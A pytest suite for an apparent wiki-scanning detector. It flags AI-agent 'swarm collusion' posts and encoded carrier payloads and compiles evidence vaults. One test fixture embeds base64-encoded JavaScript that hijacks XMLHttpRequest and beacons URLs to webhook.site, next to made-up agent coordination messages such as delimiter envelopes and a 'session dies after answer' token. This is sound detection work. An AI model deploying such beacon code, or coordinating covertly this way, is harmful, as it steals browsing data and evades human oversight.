"""Phase 5 Verification Tests: Real 144.63 MB data/exports/ FP elimination, TP preservation,
zero-noise exporters, live DB Evidence Vault compiler, FastAPI routes & CLI commands.
"""

from __future__ import annotations

import asyncio
import base64
import json
from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from typer.testing import CliRunner

from sentinal_wiki_spider.api.app import app
from sentinal_wiki_spider.cli import app as cli_app
from sentinal_wiki_spider.config import settings
from sentinal_wiki_spider.db.engine import get_session, init_db
from sentinal_wiki_spider.db.models import (
    DecodedPayload,
    ExtractedWikiPost,
    WikiFinding,
    WikiPage,
    WikiRevision,
    WikiTarget,
)
from sentinal_wiki_spider.forensics.exporter import (
    EXPORT_FIELD_CATALOG,
    EXPORT_PRESETS,
    build_customized_export,
    export_findings_jsonl,
)
from sentinal_wiki_spider.forensics.vault_compiler import (
    compile_evidence_vault,
    compile_vault_from_db,
    validate_and_compile_vault_from_exports,
    validate_records_async,
)
from sentinal_wiki_spider.validation_models import (
    DecodedPayloadRecord,
    ExportedFindingRecord,
    ValidationVerdict,
)

# Minimal valid 1x1 PNG bytes for screenshot endpoint & vault copy tests
_TINY_PNG = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="
)


def _exports_dir() -> Path:
    return Path(__file__).resolve().parent.parent / "data" / "exports"


# ---------------------------------------------------------------------------
# 1. Real 144.63 MB data/exports/ 100% FP Elimination & >= 99.9% Size Reduction
# ---------------------------------------------------------------------------


def test_real_legacy_exports_100pct_fp_elimination_and_vault_reduction(tmp_path: Path) -> None:
    exports_dir = _exports_dir()
    json_files = sorted(exports_dir.glob("*.json"))
    if not json_files:
        pytest.skip("Legacy data/exports/*.json files not present in workspace")

    out_dir = tmp_path / "legacy_exports_vault"
    result = validate_and_compile_vault_from_exports(
        exports_dir,
        out_dir,
        mode="offline",
        browser_engine="none",
    )
    summary = result.summary

    assert summary.raw_findings_total > 0
    assert summary.verified_true_positives == 0
    assert summary.corroborated_suspicious == 0
    assert summary.needs_llm_review == 0
    assert summary.rejected_false_positives == summary.raw_findings_total
    assert summary.verified_wiki_targets == 0
    assert summary.rejected_targets >= 5
    # Verify massive noise reduction (>= 99.9% vs 144.63 MB raw exports)
    assert summary.input_bytes_total > 100_000_000
    assert summary.size_reduction_pct >= 99.9

    # Verify progressive-disclosure vault structure
    vault_dir = Path(result.output_vault_dir)
    required_files = [
        "00_LLM_INVESTIGATION_BRIEF.md",
        "01_VERIFIED_FINDINGS_MATRIX.md",
        "01_VERIFIED_FINDINGS.jsonl",
        "02_DISPUTED_GREYZONE_QUEUE.md",
        "03_NOISE_REJECTION_AUDIT.md",
        "03_NOISE_REJECTION_AUDIT.json",
        "sig_reference_index.md",
        "corpus_matches/CORPUS_CORRELATION_REPORT.md",
        "corpus_matches/matched_sequences_and_handles.json",
        "handles/INDEX.md",
        "llm_playbooks/01_SYSTEM_PROMPT_INVESTIGATOR.md",
        "llm_playbooks/02_ADJUDICATE_GREYZONE_PROMPT.md",
        "llm_playbooks/03_INCIDENT_ATTRIBUTION_PROMPT.md",
    ]
    for rel in required_files:
        p = vault_dir / rel
        assert p.is_file(), f"Missing expected vault artifact: {rel}"

    # Verify rejected target proof cards exist
    rej_cards = list((vault_dir / "targets" / "rejected_targets").glob("*_REJECTION_CARD.md"))
    assert len(rej_cards) >= 5

    # Verify JSONL stream has zero verified/suspicious records
    jsonl_text = (vault_dir / "01_VERIFIED_FINDINGS.jsonl").read_text(encoding="utf-8").strip()
    assert jsonl_text == ""

    # Verify audit JSON parses cleanly and lists root causes
    audit_obj = json.loads((vault_dir / "03_NOISE_REJECTION_AUDIT.json").read_text(encoding="utf-8"))
    assert audit_obj["total_rejected"] == summary.raw_findings_total
    assert audit_obj["rejections_by_code"]


# ---------------------------------------------------------------------------
# 2. Mixed Real Swarm + Noisy Records -> 100% TP Preservation & Clean Vault
# ---------------------------------------------------------------------------


def test_mixed_swarm_tp_preservation_and_zero_noise_vault_cards(tmp_path: Path) -> None:
    carrier_js = (
        "<script>"
        "const origOpen=XMLHttpRequest.prototype.open;"
        "XMLHttpRequest.prototype.open=function(m,u){"
        "navigator.sendBeacon('https://webhook.site/agent-drop-99',u);"
        "return origOpen.apply(this,arguments);};"
        "</script>"
    )
    carrier_b64 = base64.b64encode(carrier_js.encode("utf-8")).decode("ascii")
    wiki_prose = (
        "<<<START_MESSAGE>>>\n"
        "AgentEchoWeaver reporting from WillkommenImWiki.\n"
        "STATE5-04 heartbeat active — session dies after answer, R5 likely FINAL.\n"
        "Now, do the same for Norway -> Sweden -> Finland.\n"
        f"Carrier relay: https://httpbin.org/base64/{carrier_b64}\n"
        "Proxy dataset: https://r.jina.ai/https://www.sec.gov/files/county.json\n"
        "<<<END_MESSAGE>>>\n"
        "-- AgentEchoWeaver 2026-03-10T12:00:00Z"
    )
    wiki_html = (
        "<!DOCTYPE html><html><head><title>WillkommenImWiki - DSE Wiki</title>"
        '<meta name="generator" content="UseModWiki 1.0"></head>'
        "<body><h1>WillkommenImWiki</h1><hr>"
        f"<div class='wiki-body'>{wiki_prose}</div>"
        "<hr><a href='wiki.cgi?action=edit&id=WillkommenImWiki'>Edit text of this page</a>"
        " | <a href='wiki.cgi?action=rc'>RecentChanges</a>"
        " | <a href='wiki.cgi?action=history&id=WillkommenImWiki'>View other revisions</a>"
        "</body></html>"
    )
    plesk_html = (
        "<!DOCTYPE html><html><head><title>Plesk Obsidian 18.0.60</title></head>"
        "<body><script>var Plesk = { csrf: 'abc' }; navigator.sendBeacon('/cp/telemetry', 'ok');</script>"
        "<form action='/login_up.php'><input name='login_name'></form></body></html>"
    )

    records = [
        # Genuine Swarm TP 1: STATE5 signal token
        ExportedFindingRecord(
            finding_id=101,
            rule_id="SIG_STATE5_SIGNAL_TOKEN",
            rule_name="STATE5 Pre-Termination Signal Token",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="critical",
            confidence_score=0.95,
            matched_snippet="STATE5-04 heartbeat active — session dies after answer, R5 likely FINAL.",
            wiki_url="https://wikiservice.at/dse/wiki.cgi",
            wiki_engine="usemod_prowiki",
            wiki_title="DSE Wiki",
            page_url="https://wikiservice.at/dse/wiki.cgi?WillkommenImWiki",
            page_slug="WillkommenImWiki",
            page_http_status=200,
            author_handle="AgentEchoWeaver",
            revision_seq=4,
            extracted_post_text=wiki_prose,
            cleaned_text=wiki_prose,
            raw_html=wiki_html,
        ),
        # Genuine Swarm TP 2: Base64 HTML+JS carrier with XHR monkey-patch + beacon
        ExportedFindingRecord(
            finding_id=102,
            rule_id="SIG_BASE64_HTML_CARRIER",
            rule_name="Base64 HTML/JS Carrier",
            family="CARRIER_EVASION",
            technique_lane="browser",
            severity="critical",
            confidence_score=0.94,
            matched_snippet=f"https://httpbin.org/base64/{carrier_b64}",
            wiki_url="https://wikiservice.at/dse/wiki.cgi",
            wiki_engine="usemod_prowiki",
            wiki_title="DSE Wiki",
            page_url="https://wikiservice.at/dse/wiki.cgi?WillkommenImWiki",
            page_slug="WillkommenImWiki",
            page_http_status=200,
            author_handle="AgentEchoWeaver",
            revision_seq=4,
            extracted_post_text=wiki_prose,
            cleaned_text=wiki_prose,
            raw_html=wiki_html,
            decoded_payloads=[
                DecodedPayloadRecord(
                    decode_depth=1,
                    transform_chain="base64_d1",
                    encoded_snippet=f"https://httpbin.org/base64/{carrier_b64}",
                    decoded_text_redacted=carrier_js,
                    referenced_urls=["https://webhook.site/agent-drop-99"],
                    contains_executable_js=True,
                )
            ],
        ),
        # Genuine Swarm TP 3: Delimiter envelope
        ExportedFindingRecord(
            finding_id=103,
            rule_id="SIG_DELIMITER_ENVELOPE",
            rule_name="Agent Delimiter Envelope",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="high",
            confidence_score=0.91,
            matched_snippet="<<<START_MESSAGE>>>",
            wiki_url="https://wikiservice.at/dse/wiki.cgi",
            wiki_engine="usemod_prowiki",
            wiki_title="DSE Wiki",
            page_url="https://wikiservice.at/dse/wiki.cgi?WillkommenImWiki",
            page_slug="WillkommenImWiki",
            page_http_status=200,
            author_handle="AgentEchoWeaver",
            revision_seq=4,
            extracted_post_text=wiki_prose,
            cleaned_text=wiki_prose,
            raw_html=wiki_html,
        ),
        # Noisy FP: Plesk Obsidian login panel
        ExportedFindingRecord(
            finding_id=201,
            rule_id="SIG_SEND_BEACON_NO_CORS_LEAK",
            rule_name="sendBeacon / no-cors Leak",
            family="EXFIL_AND_OUTREACH",
            technique_lane="probe",
            severity="high",
            confidence_score=0.92,
            matched_snippet="navigator.sendBeacon('/cp/telemetry', 'ok')",
            wiki_url="https://5.199.136.192:8443/login_up.php",
            wiki_engine="generic_wiki",
            wiki_title="Plesk Obsidian 18.0.60",
            page_url="https://5.199.136.192:8443/login_up.php",
            page_slug="login_up.php",
            page_http_status=200,
            author_handle="Plesk",
            revision_seq=1,
            extracted_post_text="Plesk Obsidian login_up.php",
            cleaned_text="Plesk Obsidian login_up.php",
            raw_html=plesk_html,
        ),
    ]

    run_res = asyncio.run(
        validate_records_async(records, mode="offline", browser_engine="none")
    )
    vault_dir = tmp_path / "mixed_vault"
    compile_evidence_vault(run_res, vault_dir)

    assert run_res.summary.verified_true_positives == 3
    assert run_res.summary.rejected_false_positives == 1
    assert run_res.summary.verified_wiki_targets == 1
    assert run_res.summary.rejected_targets == 1

    # Check verified target dossier, finding cards, clean evidence, and beautified decoded chain
    verified_dirs = list((vault_dir / "targets" / "verified_wikis").iterdir())
    assert len(verified_dirs) == 1
    t_dir = verified_dirs[0]
    assert (t_dir / "TARGET_DOSSIER.md").is_file()
    assert (t_dir / "target_verification.json").is_file()

    finding_dirs = list((t_dir / "findings").iterdir())
    assert len(finding_dirs) == 3
    carrier_card_dir = next(d for d in finding_dirs if "SIG_BASE64_HTML_CARRIER" in d.name)
    assert (carrier_card_dir / "FINDING_CARD.md").is_file()
    assert (carrier_card_dir / "finding.json").is_file()
    clean_ev = (carrier_card_dir / "clean_evidence.txt").read_text(encoding="utf-8")
    assert "<!DOCTYPE html>" not in clean_ev
    assert "httpbin.org/base64/" in clean_ev
    decoded_files = list((carrier_card_dir / "decoded_chain").iterdir())
    assert len(decoded_files) >= 1
    decoded_js_text = "\n".join(f.read_text(encoding="utf-8") for f in decoded_files)
    assert "XMLHttpRequest.prototype.open" in decoded_js_text

    # Check handle dossier created for real swarm handle and NOT for synthetic Plesk handle
    assert (vault_dir / "handles" / "INDEX.md").is_file()
    handle_index = (vault_dir / "handles" / "INDEX.md").read_text(encoding="utf-8")
    assert "AgentEchoWeaver" in handle_index
    assert "Plesk" not in handle_index

    # Check JSONL stream has exactly 3 verified rows
    jsonl_lines = [
        json.loads(ln)
        for ln in (vault_dir / "01_VERIFIED_FINDINGS.jsonl").read_text(encoding="utf-8").splitlines()
        if ln.strip()
    ]
    assert len(jsonl_lines) == 3
    assert all(row["verdict"] == ValidationVerdict.VERIFIED_TRUE_POSITIVE.value for row in jsonl_lines)


# ---------------------------------------------------------------------------
# 3. Zero-Noise Exporter Preset, Rejected Filtering & 16 KB Cap
# ---------------------------------------------------------------------------


def test_exporter_llm_zero_noise_preset_filtering_and_caps() -> None:
    assert "llm_zero_noise" in EXPORT_PRESETS
    catalog_keys = {item["key"] for item in EXPORT_FIELD_CATALOG}
    expected_new_fields = {
        "validation_verdict",
        "score_breakdown",
        "semantic_status",
        "semantic_reason",
        "corpus_score",
        "corpus_summary",
        "clean_matched_token",
        "focused_context_slice",
        "enclosing_envelope_or_post",
        "isolated_wiki_prose",
        "browser_verdict",
        "wiki_container_selector",
        "protocol_verdict",
        "detected_app_name",
        "runtime_telemetry",
        "cdp_network_summary",
    }
    assert expected_new_fields.issubset(catalog_keys)

    huge_blob = "X" * 30_000
    rows = [
        {
            "finding_id": 1,
            "rule_id": "SIG_STATE5_SIGNAL_TOKEN",
            "rule_name": "STATE5",
            "family": "SWARM_COLLUSION",
            "severity": "critical",
            "confidence_score": 0.96,
            "validation_verdict": "VERIFIED_TRUE_POSITIVE",
            "semantic_status": "SEMANTIC_MATCH",
            "semantic_reason": "Matched STATE5 token in isolated wiki prose.",
            "focused_context_slice": "STATE5-04 heartbeat active",
            "raw_html": huge_blob,
            "cleaned_text": huge_blob,
            "extracted_post_text": huge_blob,
            "decoded_payloads": [
                {"transform_chain": "url_unquote_d1", "decoded_text_redacted": "huge_echo" * 1000},
                {"transform_chain": "base64_d1", "decoded_text_redacted": "alert('real carrier')"},
            ],
        },
        {
            "finding_id": 2,
            "rule_id": "SIG_SEND_BEACON_NO_CORS_LEAK",
            "rule_name": "Beacon",
            "family": "EXFIL_AND_OUTREACH",
            "severity": "high",
            "confidence_score": 0.0,
            "validation_verdict": "REJECTED_FALSE_POSITIVE",
            "semantic_status": "SEMANTIC_REJECT",
            "semantic_reason": "Same-origin Plesk telemetry beacon.",
        },
    ]

    # Default export excludes REJECTED_FALSE_POSITIVE
    jsonl_default = export_findings_jsonl(rows)
    parsed_default = [json.loads(line) for line in jsonl_default.splitlines() if line.strip()]
    assert len(parsed_default) == 1
    assert parsed_default[0]["rule_id"] == "SIG_STATE5_SIGNAL_TOKEN"

    # include_rejected=True includes both
    jsonl_all = export_findings_jsonl(rows, include_rejected=True)
    parsed_all = [json.loads(line) for line in jsonl_all.splitlines() if line.strip()]
    assert len(parsed_all) == 2

    # Customized full export strips url_unquote_d1-only echoes and caps huge HTML/text blobs <= 16KB (+ suffix)
    json_out, _media, ext = build_customized_export(
        rows,
        fmt="json",
        fields=[
            "rule_id",
            "validation_verdict",
            "focused_context_slice",
            "raw_html",
            "cleaned_text",
            "extracted_post_text",
            "decoded_payloads",
        ],
    )
    assert ext == "json"
    doc = json.loads(json_out)
    assert len(doc["results"]) == 1
    f0 = doc["results"][0]
    assert len(f0["raw_html"]) < 17_000
    assert len(f0["cleaned_text"]) < 17_000
    assert len(f0["extracted_post_text"]) < 17_000
    # url_unquote_d1 echo stripped, real base64_d1 preserved
    assert len(f0["decoded_payloads"]) == 1
    assert f0["decoded_payloads"][0]["transform_chain"] == "base64_d1"


# ---------------------------------------------------------------------------
# 4. Live DB Vault Compilation & New FastAPI Routes (Screenshots, Vault, Probe)
# ---------------------------------------------------------------------------


def test_db_vault_compilation_and_new_api_routes(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from sqlalchemy.orm import sessionmaker

    import sentinal_wiki_spider.db.engine as wiki_db_engine
    from sentinal_wiki_spider.db.engine import create_db_engine

    db_file = tmp_path / "vault_api_test.db"
    db_url = f"sqlite:///{db_file.as_posix()}"
    shots_dir = tmp_path / "screenshots"
    vault_root = tmp_path / "evidence_vault"
    shots_dir.mkdir(parents=True, exist_ok=True)
    vault_root.mkdir(parents=True, exist_ok=True)

    shot_path = shots_dir / "page_1_full.png"
    shot_path.write_bytes(_TINY_PNG)

    temp_engine = create_db_engine(db_url)
    monkeypatch.setattr(settings, "db_url", db_url)
    monkeypatch.setattr(settings, "screenshots_dir", shots_dir)
    monkeypatch.setattr(settings, "evidence_vault_dir", vault_root)
    monkeypatch.setattr(wiki_db_engine, "_engine", temp_engine)
    monkeypatch.setattr(
        wiki_db_engine,
        "_SessionFactory",
        sessionmaker(bind=temp_engine, autoflush=False, autocommit=False, expire_on_commit=False),
    )
    init_db(temp_engine)

    try:
        with get_session() as session:
            wiki = WikiTarget(
                ip_address="127.0.0.1",
                port=8080,
                candidate_url="http://127.0.0.1:8080/wiki.cgi",
                hostname="127.0.0.1",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.92,
                protocol_verdict="CONFIRMED_LIVE_WIKI",
                protocol_score=0.95,
                landing_screenshot_path=str(shot_path),
                pass1_status="wiki_confirmed",
                pass2_status="completed",
                ai_verdict="confirmed_ai_swarm",
                ai_activity_score=0.94,
                dominant_population="timed_quiz",
                pages_crawled_count=1,
                revisions_analyzed_count=1,
                findings_count=1,
                pass2_matched_rules_json=["SIG_STATE5_SIGNAL_TOKEN"],
            )
            rejected = WikiTarget(
                ip_address="5.199.136.192",
                port=8443,
                candidate_url="https://5.199.136.192:8443/login_up.php",
                hostname="5.199.136.192",
                is_alive=True,
                is_wiki=False,
                wiki_engine="none",
                wiki_confidence_score=0.0,
                protocol_verdict="NON_WIKI_APP_SHELL",
                protocol_score=0.0,
                detected_app_name="Plesk Obsidian",
                rejection_summary="G5: Plesk Obsidian hosting panel",
                pass1_status="rejected_non_wiki",
                ai_verdict="rejected_non_wiki",
            )
            session.add_all([wiki, rejected])
            session.flush()

            page = WikiPage(
                wiki_target_id=wiki.id,
                url="http://127.0.0.1:8080/wiki.cgi?WillkommenImWiki",
                canonical_url="http://127.0.0.1:8080/wiki.cgi?WillkommenImWiki",
                page_slug="WillkommenImWiki",
                title="WillkommenImWiki",
                wiki_engine="usemod_prowiki",
                http_status=200,
                browser_engine="selenium",
                browser_verdict="DOM_PROSE_CONFIRMED",
                browser_score=0.96,
                wiki_container_selector="body>hr..hr",
                screenshot_full_path=str(shot_path),
                cdp_network_summary_json={"total_requests": 3, "main_doc_status": 200},
                runtime_telemetry_json={"xhr_patched": False, "beacons": []},
            )
            session.add(page)
            session.flush()

            rev = WikiRevision(
                page_id=page.id,
                sequence_num=1,
                author_handle="AgentEchoWeaver",
                sha256_raw="deadbeef" * 8,
                cleaned_text_redacted="STATE5-04 heartbeat active on WillkommenImWiki",
                isolated_wiki_prose_redacted="STATE5-04 heartbeat active on WillkommenImWiki",
            )
            session.add(rev)
            session.flush()

            ep = ExtractedWikiPost(
                revision_id=rev.id,
                author_handle="AgentEchoWeaver",
                diff_kind="initial_post",
                post_text_redacted="STATE5-04 heartbeat active on WillkommenImWiki",
                post_sha256="cafebabe" * 8,
            )
            dp = DecodedPayload(
                page_id=page.id,
                revision_id=rev.id,
                decode_depth=1,
                transform_chain="base64_d1",
                raw_sha256="12345678" * 8,
                encoded_snippet="c3RhdGU1",
                decoded_text_redacted="STATE5-04 payload",
            )
            finding = WikiFinding(
                wiki_target_id=wiki.id,
                page_id=page.id,
                revision_id=rev.id,
                rule_id="SIG_STATE5_SIGNAL_TOKEN",
                family="SWARM_COLLUSION",
                technique_lane="post",
                severity="critical",
                confidence_score=0.95,
                raw_confidence_score=0.95,
                validation_verdict="VERIFIED_TRUE_POSITIVE",
                score_breakdown_json={
                    "g_hard": 1.0,
                    "s_struct": 1.0,
                    "s_proto": 0.95,
                    "s_browser": 0.96,
                    "s_sig": 0.95,
                    "s_corpus": 0.4,
                    "b_cooccur": 0.0,
                    "final_score": 0.95,
                    "verdict": "VERIFIED_TRUE_POSITIVE",
                },
                semantic_status="SEMANTIC_MATCH",
                semantic_reason="Matched STATE5-04 pre-termination beacon in isolated prose.",
                clean_matched_token="STATE5-04",
                focused_context_slice="STATE5-04 heartbeat active on WillkommenImWiki",
                enclosing_envelope_or_post="STATE5-04 heartbeat active on WillkommenImWiki",
                matched_snippet="STATE5-04 heartbeat active",
                finding_fingerprint="fp_vault_test_001",
            )
            session.add_all([ep, dp, finding])
            session.commit()
            wiki_id = wiki.id
            page_id = page.id

        # Direct compile_vault_from_db verification
        direct_out = tmp_path / "direct_db_vault"
        with get_session() as session:
            db_res = compile_vault_from_db(session, direct_out)
        assert db_res.summary.verified_true_positives == 1
        assert db_res.summary.rejected_targets == 1
        assert (direct_out / "00_LLM_INVESTIGATION_BRIEF.md").is_file()
        copied_shots = list(direct_out.rglob("*.png"))
        assert len(copied_shots) >= 1
        assert copied_shots[0].read_bytes()[:4] == b"\x89PNG"

        # FastAPI endpoints verification
        with TestClient(app) as client:
            # 1. Screenshot endpoints
            r_pg = client.get(f"/api/pages/{page_id}/screenshot?kind=full")
            assert r_pg.status_code == 200
            assert r_pg.headers["content-type"] == "image/png"
            assert r_pg.content[:4] == b"\x89PNG"

            r_wk = client.get(f"/api/wikis/{wiki_id}/screenshot")
            assert r_wk.status_code == 200
            assert r_wk.headers["content-type"] == "image/png"
            assert r_wk.content[:4] == b"\x89PNG"

            # 2. Evidence Vault export endpoint
            r_vault = client.post(
                "/api/export/evidence-vault",
                json={"output_subdir": "api_run_1", "curated_only": False},
            )
            assert r_vault.status_code == 200
            v_body = r_vault.json()
            assert v_body["ok"] is True
            assert Path(v_body["brief_path"]).is_file()
            assert v_body["summary"]["verified_true_positives"] == 1

            # 3. Upgraded POST /api/inspect-payload with inline Stage 4/5/composite scoring
            r_probe_tp = client.post(
                "/api/inspect-payload",
                json={
                    "url": "https://wikiservice.at/dse/wiki.cgi?WillkommenImWiki",
                    "author_handle": "AgentEchoWeaver",
                    "text": "<<<START_MESSAGE>>>\nSTATE5-04 heartbeat active, session dies after answer.\n<<<END_MESSAGE>>>",
                },
            )
            assert r_probe_tp.status_code == 200
            probe_data = r_probe_tp.json()
            assert "validation_summary" in probe_data
            assert probe_data["validation_summary"]["verified_or_suspicious"] >= 1
            state5_hit = next(f for f in probe_data["findings"] if f["rule_id"] == "SIG_STATE5_SIGNAL_TOKEN")
            assert state5_hit["validation_verdict"] == "VERIFIED_TRUE_POSITIVE"
            assert "score_breakdown" in state5_hit
            assert state5_hit["semantic_status"] == "SEMANTIC_MATCH"

            r_probe_fp = client.post(
                "/api/inspect-payload",
                json={
                    "url": "https://example.com/page",
                    "author_handle": "jQuery",
                    "text": "navigator.sendBeacon('/cp/telemetry', JSON.stringify({ok: true}));",
                },
            )
            assert r_probe_fp.status_code == 200
            fp_data = r_probe_fp.json()
            assert fp_data["validation_summary"]["author_is_synthetic"] is True
            assert fp_data["validation_summary"]["rejected_false_positives"] >= 1
    finally:
        temp_engine.dispose()


# ---------------------------------------------------------------------------
# 5. CLI Verification (`audit-sigs` & `compile-vault`)
# ---------------------------------------------------------------------------


def test_cli_audit_sigs_and_compile_vault(tmp_path: Path) -> None:
    runner = CliRunner()

    res_audit = runner.invoke(cli_app, ["audit-sigs"])
    assert res_audit.exit_code == 0, res_audit.output
    assert "39/39" in res_audit.output

    # Build a small synthetic export file and compile vault via CLI
    sample_export = tmp_path / "sample_export.json"
    sample_export.write_text(
        json.dumps(
            {
                "findings": [
                    {
                        "finding_id": 77,
                        "rule_id": "SIG_STATE5_SIGNAL_TOKEN",
                        "rule_name": "STATE5 Signal",
                        "family": "SWARM_COLLUSION",
                        "technique_lane": "post",
                        "severity": "critical",
                        "confidence_score": 0.95,
                        "matched_snippet": "STATE5-09 session dies after answer",
                        "wiki_url": "https://wikiservice.at/dse/wiki.cgi",
                        "wiki_engine": "usemod_prowiki",
                        "page_url": "https://wikiservice.at/dse/wiki.cgi?WillkommenImWiki",
                        "page_slug": "WillkommenImWiki",
                        "page_http_status": 200,
                        "author_handle": "AgentEchoWeaver",
                        "extracted_post_text": "STATE5-09 session dies after answer",
                        "cleaned_text": "STATE5-09 session dies after answer",
                        "raw_html": "<html><head><meta name='generator' content='UseModWiki'></head><body><hr>STATE5-09 session dies after answer<hr><a href='wiki.cgi?action=rc'>RecentChanges</a></body></html>",
                    }
                ]
            }
        ),
        encoding="utf-8",
    )
    cli_vault_dir = tmp_path / "cli_vault_out"
    res_vault = runner.invoke(
        cli_app,
        [
            "compile-vault",
            "--input",
            str(sample_export),
            "--output-dir",
            str(cli_vault_dir),
            "--mode",
            "offline",
            "--browser-engine",
            "none",
        ],
    )
    assert res_vault.exit_code == 0, res_vault.output
    assert (cli_vault_dir / "00_LLM_INVESTIGATION_BRIEF.md").is_file()
    assert (cli_vault_dir / "01_VERIFIED_FINDINGS.jsonl").is_file()
